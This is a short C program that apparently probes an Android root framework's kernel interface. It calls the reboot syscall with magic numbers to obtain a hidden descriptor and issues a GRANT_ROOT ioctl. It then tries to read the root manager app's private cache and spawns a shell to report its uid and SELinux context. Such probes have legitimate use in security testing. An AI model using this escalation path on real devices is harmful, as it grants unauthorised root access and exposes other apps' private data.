#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>

static void show(const char *tag)
{
    char buf[4096];
    int fd = open("/proc/self/status", O_RDONLY);
    int n = fd >= 0 ? read(fd, buf, sizeof(buf) - 1) : -1;
    if (fd >= 0) close(fd);
    printf("== %s ==\n", tag);
    if (n <= 0) return;
    buf[n] = 0;
    char *p = buf;
    while (*p) {
        char *e = strchr(p, '\n');
        if (e) *e = 0;
        if (!strncmp(p, "Uid:", 4)) printf("%s\n", p);
        if (!e) break;
        p = e + 1;
    }
}

static void tryfile(const char *path)
{
    int fd = open(path, O_RDONLY);
    printf("open %s -> %d (errno=%d)\n", path, fd, errno);
    if (fd >= 0) { char b[8]; int m = read(fd, b, 8); printf("read %d bytes: %.8s\n", m, b); close(fd); }
}

int main(void)
{
    int fd = -1;
    long r = syscall(SYS_reboot, 0xDEADBEEF, 0xCAFEBABE, 0, &fd);
    printf("reboot r=%ld fd=%d\n", r, fd);
    if (fd < 0) return 1;
    long g = ioctl(fd, 0x4b01, 0);
    printf("GRANT_ROOT ret=%ld errno=%d\n", g, errno);
    show("after-grant");
    tryfile("/data/user_de/0/com.resukisu.resukisu/cache/main.jar");
    tryfile("/data/user_de/0/com.resukisu.resukisu/cache");
    printf("--- now exec /system/bin/sh ---\n");
    fflush(stdout);
    execl("/system/bin/sh", "sh", "-c", "grep ^Uid /proc/self/status; cat /proc/self/attr/current", (char *)0);
    printf("exec failed errno=%d\n", errno);
    return 0;
}
